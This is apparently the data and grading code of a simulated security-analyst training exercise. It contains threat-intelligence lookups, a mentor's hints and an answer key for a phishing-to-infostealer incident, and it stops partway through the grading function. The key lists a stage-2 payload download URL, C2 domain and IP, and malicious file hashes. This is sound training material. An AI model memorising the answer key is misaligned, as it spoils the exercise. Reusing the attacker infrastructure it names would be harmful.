    'cdn-eu-settlements.top': {
      indicator: 'cdn-eu-settlements.top',
      type: 'Domain',
      verdict: 'malicious',
      detections: 19,
      totalEngines: 94,
      label: 'Malware Distribution / C2',
      metadata: {
        'Resolved IP': '91.215.85.142',
        'Registrar': 'Nicenic International Group Co., Limited',
        'Creation Date': '2026-11-26 (3 days ago)',
        'TLS Issuer': 'Self-Signed (CN=cdn-eu-settlements.top)',
        'Categories': 'malware, command-and-control'
      },
      tags: ['c2', 'newly-registered', 'lumma-infra', 'payload-staging'],
      vendors: [
        { engine: 'CRDF', result: 'Malicious' },
        { engine: 'ESET', result: 'Malware' },
        { engine: 'Fortinet', result: 'Malicious' },
        { engine: 'Google Safebrowsing', result: 'Malware' },
        { engine: 'Sophos', result: 'Command and Control' }
      ]
    },
    // C2 IP
    '91.215.85.142': {
      indicator: '91.215.85.142',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 24,
      totalEngines: 94,
      label: 'LummaC2 Command & Control Server',
      metadata: {
        'ASN': 'AS210644 (Aeza International Ltd)',
        'Country': 'NL (Netherlands)',
        'Associated Domains': 'cdn-eu-settlements.top, panel-sync-eu.top',
        'Open Ports (Observed)': '22, 443, 8443',
        'Last Analysis': '2026-11-29 08:52:00 UTC'
      },
      tags: ['lumma-c2', 'bulletproof-hosting', 'stealer-gate', 'malicious'],
      vendors: [
        { engine: 'AbuseIPDB', result: 'Malicious (Confidence 98%)' },
        { engine: 'BitDefender', result: 'Malware' },
        { engine: 'CrowdSec', result: 'Malicious' },
        { engine: 'ESET', result: 'Malware' },
        { engine: 'Kaspersky', result: 'Malware' }
      ]
    },
    // Phishing sender domain
    'nordic-invoicing-eu.com': {
      indicator: 'nordic-invoicing-eu.com',
      type: 'Domain',
      verdict: 'malicious',
      detections: 14,
      totalEngines: 94,
      label: 'Phishing / Brand Impersonation',
      metadata: {
        'Resolved IP': '194.87.139.214',
        'Registrar': 'NameCheap, Inc.',
        'Creation Date': '2026-11-24 (5 days ago)',
        'Categories': 'phishing, newly-registered-domain'
      },
      tags: ['phishing', 'lookalike-domain', 'smtp-sender', 'newly-registered'],
      vendors: [
        { engine: 'BitDefender', result: 'Phishing' },
        { engine: 'ESET', result: 'Phishing' },
        { engine: 'Forcepoint ThreatSeeker', result: 'Phishing' },
        { engine: 'Netcraft', result: 'Phishing' }
      ]
    },
    // Phishing relay IP
    '194.87.139.214': {
      indicator: '194.87.139.214',
      type: 'IPv4 Address',
      verdict: 'malicious',
      detections: 11,
      totalEngines: 94,
      label: 'Suspicious SMTP Phishing Relay',
      metadata: {
        'ASN': 'AS49505 (VDSina Cloud Hosting)',
        'Country': 'NL (Netherlands)',
        'Reverse DNS': 'mail.nordic-invoicing-eu.com',
        'Open Ports (Observed)': '25, 80, 587'
      },
      tags: ['phishing-relay', 'spam-source', 'smtp'],
      vendors: [
        { engine: 'Spamhaus', result: 'Listed (SBL)' },
        { engine: 'Fortinet', result: 'Phishing' },
        { engine: 'Kaspersky', result: 'Phishing' }
      ]
    },
    // Benign vendor domain
    'nordicfreight.eu': {
      indicator: 'nordicfreight.eu',
      type: 'Domain',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Legitimate Logistics Provider',
      metadata: {
        'Resolved IP': '185.199.108.153',
        'Registrar': 'Key-Systems GmbH (EURid)',
        'Creation Date': '2016-04-12',
        'Categories': 'business, shipping-logistics'
      },
      tags: ['clean', 'established-domain', 'spf-valid'],
      vendors: [
        { engine: 'Google Safebrowsing', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Fortinet', result: 'Clean' },
        { engine: 'Sophos', result: 'Clean' }
      ]
    },
    // Benign corporate domain
    'meridian-logistics.eu': {
      indicator: 'meridian-logistics.eu',
      type: 'Domain',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Internal Corporate Domain',
      metadata: {
        'Resolved IP': '10.42.0.10 (Internal)',
        'Registrar': 'DENIC / Key-Systems GmbH',
        'Creation Date': '2014-09-03',
        'Categories': 'corporate, logistics'
      },
      tags: ['clean', 'corporate', 'dmarc-reject'],
      vendors: [
        { engine: 'Google Safebrowsing', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Microsoft', result: 'Clean' }
      ]
    },
    // Benign noise: Windows Update
    'download.windowsupdate.com': {
      indicator: 'download.windowsupdate.com',
      type: 'Domain',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Microsoft Windows Update CDN',
      metadata: {
        'Resolved IP': '20.190.159.68',
        'Organization': 'Microsoft Corporation',
        'Categories': 'software-updates, trusted-cdn'
      },
      tags: ['clean', 'microsoft', 'os-update'],
      vendors: [
        { engine: 'Microsoft', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Fortinet', result: 'Clean' }
      ]
    },
    '20.190.159.68': {
      indicator: '20.190.159.68',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Microsoft Corporation (AS8075)',
      metadata: {
        'ASN': 'AS8075 (Microsoft Corporation)',
        'Country': 'US (United States)',
        'Hostname': 'download.windowsupdate.com'
      },
      tags: ['clean', 'microsoft', 'trusted-infrastructure'],
      vendors: [
        { engine: 'Microsoft', result: 'Clean' },
        { engine: 'CrowdSec', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' }
      ]
    },
    // Benign noise: Slack
    'edgeapi.slack.com': {
      indicator: 'edgeapi.slack.com',
      type: 'Domain',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Slack Technologies Edge API',
      metadata: {
        'Resolved IP': '54.230.149.82',
        'Organization': 'Slack Technologies / Amazon CloudFront',
        'Categories': 'collaboration, saas'
      },
      tags: ['clean', 'slack', 'cloudfront'],
      vendors: [
        { engine: 'Google Safebrowsing', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' },
        { engine: 'Sophos', result: 'Clean' }
      ]
    },
    '54.230.149.82': {
      indicator: '54.230.149.82',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Amazon CloudFront (AS16509)',
      metadata: {
        'ASN': 'AS16509 (Amazon.com, Inc.)',
        'Country': 'US (United States)',
        'Hostname': 'edgeapi.slack.com'
      },
      tags: ['clean', 'cdn', 'aws-cloudfront'],
      vendors: [
        { engine: 'Microsoft', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' }
      ]
    },
    // Benign noise: Office 365
    '52.98.164.18': {
      indicator: '52.98.164.18',
      type: 'IPv4 Address',
      verdict: 'clean',
      detections: 0,
      totalEngines: 94,
      label: 'Microsoft Exchange Online',
      metadata: {
        'ASN': 'AS8075 (Microsoft Corporation)',
        'Country': 'IE (Ireland)',
        'Hostname': 'outlook.office365.com'
      },
      tags: ['clean', 'office365', 'exchange-online'],
      vendors: [
        { engine: 'Microsoft', result: 'Clean' },
        { engine: 'ESET', result: 'Clean' }
      ]
    }
  };

  const whois = {
    'cdn-eu-settlements.top': {
      query: 'cdn-eu-settlements.top',
      objectType: 'Domain',
      registrar: 'Nicenic International Group Co., Limited (IANA ID: 3765)',
      created: '2026-11-26T14:22:08Z (3 days ago)',
      updated: '2026-11-26T14:25:19Z',
      expires: '2027-11-26T14:22:08Z',
      registrantOrg: 'REDACTED FOR PRIVACY',
      registrantCountry: 'RU',
      status: ['clientTransferProhibited', 'addPeriod'],
      nameServers: ['ns1.bulletproof-dns.net', 'ns2.bulletproof-dns.net'],
      abuseEmail: 'abuse@nicenic.net'
    },
    '91.215.85.142': {
      query: '91.215.85.142',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2024-06-11T09:00:00Z',
      updated: '2026-10-04T11:18:40Z',
      expires: 'N/A',
      registrantOrg: 'Aeza International Ltd (AEZA-NET-EU)',
      registrantCountry: 'NL',
      asn: 'AS210644',
      cidr: '91.215.85.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.aeza.net', 'ns2.aeza.net'],
      abuseEmail: 'abuse@aeza.net'
    },
    'nordic-invoicing-eu.com': {
      query: 'nordic-invoicing-eu.com',
      objectType: 'Domain',
      registrar: 'NameCheap, Inc. (IANA ID: 1068)',
      created: '2026-11-24T19:08:44Z (5 days ago)',
      updated: '2026-11-24T19:11:02Z',
      expires: '2027-11-24T19:08:44Z',
      registrantOrg: 'Withheld for Privacy ehf',
      registrantCountry: 'IS',
      status: ['clientTransferProhibited'],
      nameServers: ['dns1.registrar-servers.com', 'dns2.registrar-servers.com'],
      abuseEmail: 'abuse@namecheap.com'
    },
    '194.87.139.214': {
      query: '194.87.139.214',
      objectType: 'IPv4 Allocation (RIPE NCC)',
      registrar: 'RIPE Network Coordination Centre',
      created: '2023-02-19T12:00:00Z',
      updated: '2026-08-14T16:40:12Z',
      expires: 'N/A',
      registrantOrg: 'VDSina Cloud Hosting B.V.',
      registrantCountry: 'NL',
      asn: 'AS49505',
      cidr: '194.87.139.0/24',
      status: ['ASSIGNED PA'],
      nameServers: ['ns1.vdsina.net', 'ns2.vdsina.net'],
      abuseEmail: 'abuse@vdsina.com'
    },
    'nordicfreight.eu': {
      query: 'nordicfreight.eu',
      objectType: 'Domain',
      registrar: 'Key-Systems GmbH (EURid)',
      created: '2016-04-12T08:15:00Z',
      updated: '2026-04-10T10:02:11Z',
      expires: '2028-04-12T08:15:00Z',
      registrantOrg: 'NordicFreight Europe AB',
      registrantCountry: 'SE',
      status: ['ok', 'serverTransferProhibited'],
      nameServers: ['ns1.nordicfreight.eu', 'ns2.nordicfreight.eu'],
      abuseEmail: 'abuse@key-systems.net'
    },
    'meridian-logistics.eu': {
      query: 'meridian-logistics.eu',
      objectType: 'Domain',
      registrar: 'Key-Systems GmbH (EURid)',
      created: '2014-09-03T11:30:00Z',
      updated: '2026-09-01T07:45:00Z',
      expires: '2028-09-03T11:30:00Z',
      registrantOrg: 'Meridian Logistics GmbH',
      registrantCountry: 'DE',
      status: ['ok'],
      nameServers: ['ns1.meridian-logistics.eu', 'ns2.meridian-logistics.eu'],
      abuseEmail: 'secops@meridian-logistics.eu'
    },
    'download.windowsupdate.com': {
      query: 'download.windowsupdate.com',
      objectType: 'Domain (windowsupdate.com)',
      registrar: 'MarkMonitor Inc. (IANA ID: 292)',
      created: '1997-08-29T04:00:00Z',
      updated: '2026-07-28T09:20:00Z',
      expires: '2027-08-28T04:00:00Z',
      registrantOrg: 'Microsoft Corporation',
      registrantCountry: 'US',
      status: ['clientDeleteProhibited', 'clientTransferProhibited', 'serverUpdateProhibited'],
      nameServers: ['ns1-205.azure-dns.com', 'ns2-205.azure-dns.net'],
      abuseEmail: 'abusecomplaints@markmonitor.com'
    },
    '20.190.159.68': {
      query: '20.190.159.68',
      objectType: 'IPv4 Allocation (ARIN)',
      registrar: 'ARIN',
      created: '2017-10-18T00:00:00Z',
      updated: '2025-11-02T14:12:00Z',
      expires: 'N/A',
      registrantOrg: 'Microsoft Corporation',
      registrantCountry: 'US',
      asn: 'AS8075',
      cidr: '20.190.128.0/18',
      status: ['Direct Allocation'],
      nameServers: ['ns1.msft.net', 'ns2.msft.net'],
      abuseEmail: 'abuse@microsoft.com'
    },
    'edgeapi.slack.com': {
      query: 'edgeapi.slack.com',
      objectType: 'Domain (slack.com)',
      registrar: 'MarkMonitor Inc. (IANA ID: 292)',
      created: '1998-06-15T04:00:00Z',
      updated: '2026-05-12T10:11:00Z',
      expires: '2028-06-14T04:00:00Z',
      registrantOrg: 'Slack Technologies, LLC',
      registrantCountry: 'US',
      status: ['clientTransferProhibited', 'serverDeleteProhibited'],
      nameServers: ['ns-1168.awsdns-18.org', 'ns-303.awsdns-37.com'],
      abuseEmail: 'abusecomplaints@markmonitor.com'
    },
    '54.230.149.82': {
      query: '54.230.149.82',
      objectType: 'IPv4 Allocation (ARIN)',
      registrar: 'ARIN',
      created: '2013-03-11T00:00:00Z',
      updated: '2025-09-18T08:00:00Z',
      expires: 'N/A',
      registrantOrg: 'Amazon.com, Inc. (Amazon CloudFront)',
      registrantCountry: 'US',
      asn: 'AS16509',
      cidr: '54.230.0.0/16',
      status: ['Direct Allocation'],
      nameServers: ['ns1.amzndns.com', 'ns2.amzndns.net'],
      abuseEmail: 'abuse@amazonaws.com'
    },
    '52.98.164.18': {
      query: '52.98.164.18',
      objectType: 'IPv4 Allocation (ARIN)',
      registrar: 'ARIN',
      created: '2015-05-04T00:00:00Z',
      updated: '2025-06-12T00:00:00Z',
      expires: 'N/A',
      registrantOrg: 'Microsoft Corporation (Exchange Online)',
      registrantCountry: 'IE',
      asn: 'AS8075',
      cidr: '52.96.0.0/14',
      status: ['Direct Allocation'],
      nameServers: ['ns1.msft.net', 'ns2.msft.net'],
      abuseEmail: 'abuse@microsoft.com'
    }
  };

  const shodan = {
    '91.215.85.142': {
      ip: '91.215.85.142',
      asn: 'AS210644',
      org: 'Aeza International Ltd',
      isp: 'Aeza Hosting NL',
      country: 'Netherlands (Amsterdam)',
      lastSeen: '2026-11-29 06:40 UTC',
      hostnames: ['cdn-eu-settlements.top', 'panel-sync-eu.top'],
      tags: ['self-signed', 'cloud'],
      services: [
        {
          port: 22,
          proto: 'tcp',
          product: 'OpenSSH 8.9p1 Ubuntu',
          banner: 'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10'
        },
        {
          port: 443,
          proto: 'tcp',
          product: 'nginx 1.24.0',
          banner:
            'HTTP/1.1 403 Forbidden\nServer: nginx/1.24.0 (Ubuntu)\nTLS Cert Subject: CN=cdn-eu-settlements.top (Self-Signed)\nTLS SHA-1: 8e:42:91:0a:7c:11:b3:d9:45:e0'
        },
        {
          port: 8443,
          proto: 'tcp',
          product: 'Custom HTTP Listener',
          banner:
            'HTTP/1.1 404 Not Found\nServer: openresty\nContent-Type: text/plain\nX-Gate-Node: eu-04\nNote: Observed C2 beacon endpoint (/gate/telemetry)'
        }
      ]
    },
    '194.87.139.214': {
      ip: '194.87.139.214',
      asn: 'AS49505',
      org: 'VDSina Cloud Hosting B.V.',
      isp: 'VDSina NL',
      country: 'Netherlands (Amsterdam)',
      lastSeen: '2026-11-29 05:18 UTC',
      hostnames: ['mail.nordic-invoicing-eu.com', 'nordic-invoicing-eu.com'],
      tags: ['smtp', 'mail-relay'],
      services: [
        {
          port: 25,
          proto: 'tcp',
          product: 'Postfix smtpd',
          banner: '220 mail.nordic-invoicing-eu.com ESMTP Postfix (Ubuntu)'
        },
        {
          port: 80,
          proto: 'tcp',
          product: 'nginx 1.22.1',
          banner: 'HTTP/1.1 301 Moved Permanently\nServer: nginx/1.22.1\nLocation: https://nordic-invoicing-eu.com/'
        },
        {
          port: 587,
          proto: 'tcp',
          product: 'Postfix submission',
          banner: '220 mail.nordic-invoicing-eu.com ESMTP Postfix\n250-STARTTLS\n250-AUTH PLAIN LOGIN'
        }
      ]
    },
    '20.190.159.68': {
      ip: '20.190.159.68',
      asn: 'AS8075',
      org: 'Microsoft Corporation',
      isp: 'Microsoft Azure',
      country: 'United States (Redmond)',
      lastSeen: '2026-11-29 07:10 UTC',
      hostnames: ['download.windowsupdate.com'],
      tags: ['cdn', 'microsoft'],
      services: [
        {
          port: 80,
          proto: 'tcp',
          product: 'Microsoft-IIS/10.0',
          banner: 'HTTP/1.1 400 Bad Request\nServer: Microsoft-IIS/10.0'
        },
        {
          port: 443,
          proto: 'tcp',
          product: 'Microsoft-IIS/10.0 (TLS)',
          banner: 'HTTP/1.1 200 OK\nTLS Cert Issuer: Microsoft Azure RSA TLS Issuing CA 04'
        }
      ]
    },
    '54.230.149.82': {
      ip: '54.230.149.82',
      asn: 'AS16509',
      org: 'Amazon.com, Inc.',
      isp: 'Amazon CloudFront',
      country: 'United States (Seattle)',
      lastSeen: '2026-11-29 08:05 UTC',
      hostnames: ['edgeapi.slack.com'],
      tags: ['cdn', 'cloudfront'],
      services: [
        {
          port: 443,
          proto: 'tcp',
          product: 'CloudFront Edge',
          banner: 'HTTP/1.1 403 Forbidden\nServer: CloudFront\nX-Cache: Error from cloudfront'
        }
      ]
    },
    '52.98.164.18': {
      ip: '52.98.164.18',
      asn: 'AS8075',
      org: 'Microsoft Corporation',
      isp: 'Microsoft Exchange Online',
      country: 'Ireland (Dublin)',
      lastSeen: '2026-11-29 08:20 UTC',
      hostnames: ['outlook.office365.com'],
      tags: ['cloud', 'office365'],
      services: [
        {
          port: 443,
          proto: 'tcp',
          product: 'Microsoft-IIS/10.0',
          banner: 'HTTP/1.1 302 Found\nTLS Cert Subject: CN=outlook.com'
        }
      ]
    }
  };

  // Domain -> IP aliases so searching a domain in Shodan resolves to its host record seamlessly
  const shodanAliases = {
    'cdn-eu-settlements.top': '91.215.85.142',
    'panel-sync-eu.top': '91.215.85.142',
    'nordic-invoicing-eu.com': '194.87.139.214',
    'mail.nordic-invoicing-eu.com': '194.87.139.214',
    'download.windowsupdate.com': '20.190.159.68',
    'edgeapi.slack.com': '54.230.149.82',
    'outlook.office365.com': '52.98.164.18'
  };

  /* ------------------------------------------------------------------------
     4. Simulated DNS Records (for Terminal `dig` command)
     ------------------------------------------------------------------------ */
  const dns = {
    'cdn-eu-settlements.top': {
      A: ['91.215.85.142'],
      TXT: ['"v=spf1 -all"'],
      MX: [],
      NS: ['ns1.bulletproof-dns.net.', 'ns2.bulletproof-dns.net.'],
      ttl: 300
    },
    'nordic-invoicing-eu.com': {
      A: ['194.87.139.214'],
      MX: ['10 mail.nordic-invoicing-eu.com.'],
      TXT: ['"v=spf1 ip4:194.87.139.214 ~all"'],
      NS: ['dns1.registrar-servers.com.', 'dns2.registrar-servers.com.'],
      ttl: 600
    },
    'mail.nordic-invoicing-eu.com': {
      A: ['194.87.139.214'],
      MX: [],
      TXT: [],
      NS: ['dns1.registrar-servers.com.'],
      ttl: 600
    },
    'nordicfreight.eu': {
      A: ['185.199.108.153'],
      MX: ['10 mx1.nordicfreight.eu.', '20 mx2.nordicfreight.eu.'],
      TXT: ['"v=spf1 include:_spf.nordicfreight.eu -all"', '"v=DMARC1; p=none; rua=mailto:dmarc@nordicfreight.eu"'],
      NS: ['ns1.nordicfreight.eu.', 'ns2.nordicfreight.eu.'],
      ttl: 3600
    },
    'meridian-logistics.eu': {
      A: ['10.42.0.10'],
      MX: ['10 mx01.meridian-logistics.eu.'],
      TXT: ['"v=spf1 ip4:10.42.0.10 -all"', '"v=DMARC1; p=reject; rua=mailto:secops@meridian-logistics.eu"'],
      NS: ['ns1.meridian-logistics.eu.', 'ns2.meridian-logistics.eu.'],
      ttl: 3600
    },
    'download.windowsupdate.com': {
      A: ['20.190.159.68'],
      MX: [],
      TXT: [],
      NS: ['ns1-205.azure-dns.com.'],
      ttl: 1800
    },
    'edgeapi.slack.com': {
      A: ['54.230.149.82'],
      MX: [],
      TXT: [],
      NS: ['ns-1168.awsdns-18.org.'],
      ttl: 300
    }
  };

  /* ------------------------------------------------------------------------
     4b. GeoIP Infrastructure Records (for OSINT Browser GeoIP Map)
     ------------------------------------------------------------------------ */
  const geoip = {
    '91.215.85.142': {
      ip: '91.215.85.142',
      city: 'Amsterdam',
      country: 'Netherlands (NL)',
      lat: 52.3676,
      lon: 4.9041,
      asn: 'AS210644',
      org: 'Aeza International Ltd',
      verdict: 'malicious',
      context: 'Confirmed LummaC2 staging & telemetry exfiltration server (ports 443, 8443; cdn-eu-settlements.top).'
    },
    '194.87.139.214': {
      ip: '194.87.139.214',
      city: 'Amsterdam',
      country: 'Netherlands (NL)',
      lat: 52.3105,
      lon: 4.7683,
      asn: 'AS49505',
      org: 'VDSina Cloud Hosting B.V.',
      verdict: 'malicious',
      context: 'Originating SMTP relay for spoofed invoice spearphishing (mail.nordic-invoicing-eu.com).'
    },
    '185.199.108.153': {
      ip: '185.199.108.153',
      city: 'Stockholm',
      country: 'Sweden (SE)',
      lat: 59.3293,
      lon: 18.0686,
      asn: 'AS54113',
      org: 'NordicFreight Europe AB / Fastly',
      verdict: 'clean',
      context: 'Legitimate vendor web portal (nordicfreight.eu).'
    },
    '20.190.159.68': {
      ip: '20.190.159.68',
      city: 'Redmond, WA',
      country: 'United States (US)',
      lat: 47.674,
      lon: -122.1215,
      asn: 'AS8075',
      org: 'Microsoft Corporation',
      verdict: 'clean',
      context: 'Trusted Microsoft Windows Update CDN endpoint (download.windowsupdate.com).'
    },
    '54.230.149.82': {
      ip: '54.230.149.82',
      city: 'Seattle, WA',
      country: 'United States (US)',
      lat: 47.6062,
      lon: -122.3321,
      asn: 'AS16509',
      org: 'Amazon CloudFront',
      verdict: 'clean',
      context: 'Benign Slack Edge API infrastructure (edgeapi.slack.com).'
    },
    '52.98.164.18': {
      ip: '52.98.164.18',
      city: 'Dublin',
      country: 'Ireland (IE)',
      lat: 53.3498,
      lon: -6.2603,
      asn: 'AS8075',
      org: 'Microsoft Exchange Online',
      verdict: 'clean',
      context: 'Corporate Microsoft 365 Exchange sync endpoint (outlook.office365.com).'
    }
  };

  /* ------------------------------------------------------------------------
     4c. TeamChat Scenario Context & Non-Spoiler Mentor Hints
     ------------------------------------------------------------------------ */
  const teamchat = {
    triageChannelName: 'inc-2026-01-triage',
    triageTopic: 'Active Incident Triage // FIN-WKSTN-04 (Meridian Logistics GmbH)',
    triageMessages: [
      {
        author: 'SOC-Automation',
        initials: 'SA',
        role: 'SOAR Bot',
        kind: 'system',
        time: '08:46',
        body:
          '[ESCALATION INC-2026-01] Endpoint FIN-WKSTN-04 (10.42.14.88, user m.keller) triggered anomalous child-process & outbound network alerts shortly after receiving an external invoice email. Mail artifact and SIEM telemetry attached to workstation.'
      },
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '08:48',
        body:
          'Assigned INC-2026-01 to our junior CTI analyst on shift. Keep all unverified IOCs defanged in external channels and submit the completed triage report via CaseNotes once the attack chain is mapped.'
      }
    ],
    dmMessages: [
      {
        author: 'Marek Novák',
        initials: 'MN',
        role: 'Lead CTI Analyst',
        kind: 'mentor',
        time: '08:49',
        body:
          'Morning — I just assigned INC-2026-01 ("Finance Desk Spearphishing & InfoStealer") to you.\n\n' +
          'Accounts Payable (m.keller on FIN-WKSTN-04) received an urgent freight settlement email around 08:41 UTC and our EDR flagged follow-on activity a couple minutes later. Your objective is to reconstruct the full attack chain using Mail Client, LogViewer, Terminal, and the OSINT Browser, then submit your CTI report in CaseNotes & Report.\n\n' +
          'Take your time separating normal corporate noise from actual malicious activity. If you hit a wall at any stage, click one of the quick questions below and I will point you in the right direction.'
      }
    ],
    hints: [
      {
        id: 'start',
        question: 'Where should I start?',
        reply:
          'Start with the initial trigger: open the Mail Client and triage the escalated message in the inbox. From there, pivot to LogViewer to see what actually executed on FIN-WKSTN-04 right after the email arrived. Keep CaseNotes open as a scratchpad so you can collect artifacts as you go.'
      },
      {
        id: 'email',
        question: 'What should I look for in the phishing email?',
        reply:
          'Never trust the display "From" address alone. Click "View Raw Headers / .eml Source" to compare the visible sender against Return-Path, the originating Received IP, and Authentication-Results (SPF, DKIM, DMARC). Also check the attachment extension carefully and copy its SHA-256 hash so you can run it through VirusTotal in the OSINT Browser.'
      },
      {
        id: 'powershell',
        question: 'I found a PowerShell command in LogViewer — how do I analyze it?',
        reply:
          'Click that PowerShell row in LogViewer to open the Event Detail Inspector at the bottom. Copy the Base64 value passed to -EncodedCommand, open the Terminal, and run: base64 -d <paste_string>. Our workstation utility automatically handles PowerShell UTF-16LE encoding and will show you the cleartext script.'
      },
      {
        id: 'osint',
        question: 'How do I investigate the domain/IP I found?',
        reply:
          'Use both the OSINT Browser and the Terminal to corroborate infrastructure across sources:\n' +
          '1. VirusTotal tab: check detection ratio, tags, and contacted infrastructure for hashes, domains, and IPs.\n' +
          '2. WHOIS / RDAP tab (or `whois` in Terminal): look at the creation date, registrar, and hosting ASN — newly registered domains are a major red flag.\n' +
          '3. Shodan & GeoIP Map tabs: inspect open ports, banners, and geolocation, and compare against normal corporate traffic.'
      },
      {
        id: 'report',
        question: 'What do I need to include in the final report?',
        reply:
          'Open CaseNotes & Report and switch to the Incident Report tab. You will need:\n' +
          '- A confirmed malicious SHA-256 hash from the intrusion\n' +
          '- The confirmed Stage-2 C2 domain and its resolved C2 IP address\n' +
          '- The decoded Stage-2 payload URL (or executable filename)\n' +
          '- Accurate MITRE ATT&CK techniques backed strictly by evidence in our logs\n' +
          '- An appropriate TLP classification for an active internal corporate incident containing victim details.\n' +
          'Once submitted, I will review it immediately.'
      }
    ]
  };

  /* ------------------------------------------------------------------------
     5. Case 01 Peer-Review Evaluation Reference & Report Schema
     ------------------------------------------------------------------------ */
  const evaluation = {
    fields: [
      {
        key: 'maliciousHash',
        label: 'Confirmed Malicious File Hash (SHA-256)',
        hint: '64-char hex',
        placeholder: 'Paste confirmed malicious SHA-256 hash...',
        stixType: 'sha256'
      },
      {
        key: 'c2Domain',
        label: 'Confirmed C2 Domain',
        hint: 'e.g. example[.]tld',
        placeholder: 'Enter C2 / Stage-2 payload domain...',
        stixType: 'domain'
      },
      {
        key: 'c2Ip',
        label: 'Confirmed C2 IP Address',
        hint: 'IPv4',
        placeholder: 'Enter resolved C2 server IPv4 address...',
        stixType: 'ipv4'
      },
      {
        key: 'stage2Payload',
        label: 'Decoded Payload / Stage 2 URL (or Filename)',
        hint: 'From Base64 cradle',
        placeholder: 'Enter decoded Stage-2 URL or executable filename...',
        stixType: 'url_or_file'
      }
    ],
    validMaliciousHashes: {
      'a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92':
        'Invoice_Q4_Settlement.pdf.lnk (Phishing LNK Dropper, 48/72 VT)',
      'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53':
        'svc_host.exe (Stage-2 LummaC2 InfoStealer, 56/72 VT)'
    },
    benignHashes: [
      '4d91a6b3c80e2f7159a4b0c6e8123f4d7b2a9e01c5f83d6a4e1b7c920f3a8d14'
    ],
    c2Domain: 'cdn-eu-settlements.top',
    phishingSenderDomain: 'nordic-invoicing-eu.com',
    c2Ip: '91.215.85.142',
    phishingRelayIp: '194.87.139.214',
    stage2Url: 'https://cdn-eu-settlements.top/stage2/svc_host.exe',
    stage2Filename: 'svc_host.exe',
    mitreOptions: [
      {
        id: 'T1566.001',
        name: 'Spearphishing Attachment',
        tactic: 'Initial Access',
        correct: true,
        reason: 'Initial access occurred via the spoofed invoice email carrying Invoice_Q4_Settlement.pdf.lnk.'
      },
      {
        id: 'T1059.001',
        name: 'Command and Scripting Interpreter: PowerShell',
        tactic: 'Execution',
        correct: true,
        reason: 'The LNK invoked cmd.exe to run an obfuscated PowerShell -EncodedCommand cradle.'
      },
      {
        id: 'T1105',
        name: 'Ingress Tool Transfer',
        tactic: 'Command and Control',
        correct: true,
        reason: 'PowerShell downloaded the Stage-2 executable (svc_host.exe) from the external C2 host.'
      },
      {
        id: 'T1110.003',
        name: 'Brute Force: Password Spraying',
        tactic: 'Credential Access',
        correct: false,
        reason: 'No authentication brute-force or password spraying telemetry was observed in INC-2026-01.'
      },
      {
        id: 'T1486',
        name: 'Data Encrypted for Impact',
        tactic: 'Impact',
        correct: false,
        reason: 'The Stage-2 payload is an InfoStealer (exfiltrating data), not ransomware encrypting files.'
      },
      {
        id: 'T1021.001',
        name: 'Remote Services: Remote Desktop Protocol',
        tactic: 'Lateral Movement',
        correct: false,
        reason: 'No RDP lateral movement or port 3389 connections occurred in the endpoint logs.'
      }
    ],
    recommendedTlp: 'TLP:AMBER',
    tlpOptions: [
      { value: 'TLP:CLEAR', label: 'TLP:CLEAR — Unlimited disclosure' },
      { value: 'TLP:GREEN', label: 'TLP:GREEN — Limited to community' },
      { value: 'TLP:AMBER', label: 'TLP:AMBER — Limited to organization / need-to-know' },
      { value: 'TLP:RED', label: 'TLP:RED — Eyes and ears only (named recipients)' }
    ],
    evaluate: function (draft, normalize, normalizePayload) {
      const items = [];

      const cleanHash = String(draft.maliciousHash || '').trim().toLowerCase().replace(/^sha-?256:\s*/i, '');
      if (cleanHash && evaluation.validMaliciousHashes[cleanHash]) {
        items.push({
          label: 'Confirmed Malicious File Hash (SHA-256)',
          status: 'pass',
          detail: 'Accurate. Verified malicious artifact: ' + evaluation.validMaliciousHashes[cleanHash] + '.'
        });
      } else if (cleanHash && evaluation.benignHashes.includes(cleanHash)) {
        items.push({
          label: 'Confirmed Malicious File Hash (SHA-256)',
          status: 'miss',
          detail: 'That SHA-256 belongs to the benign HR PDF (0/72 Clean on VirusTotal). Check the escalated invoice attachment or the dropped executable in LogViewer.'
        });
      } else {
        items.push({
          label: 'Confirmed Malicious File Hash (SHA-256)',
          status: 'miss',
          detail: cleanHash
            ? 'Submitted hash does not match a confirmed malicious artifact from INC-2026-01. Verify the SHA-256 from the Mail Client attachment or LogViewer payload in VirusTotal.'
            : 'Missing. Extract the SHA-256 hash from the escalated email attachment or the dropped binary in LogViewer and validate it in VirusTotal.'
        });
      }

      const cleanDomain = normalize(draft.c2Domain);
      if (cleanDomain === evaluation.c2Domain) {
        items.push({
          label: 'Confirmed C2 Domain',
          status: 'pass',
          detail: 'Accurate. Correctly identified the newly registered payload staging & C2 domain.'
        });
      } else if (cleanDomain === evaluation.phishingSenderDomain) {
        items.push({
          label: 'Confirmed C2 Domain',
          status: 'warn',
          detail: 'Close — that is the spoofed phishing SMTP sender domain from the raw headers, not the Stage-2 C2/payload domain contacted by PowerShell. Decode the PowerShell command or check DNS telemetry in LogViewer.'
        });
      } else {
        items.push({
          label: 'Confirmed C2 Domain',
          status: 'miss',
          detail: cleanDomain
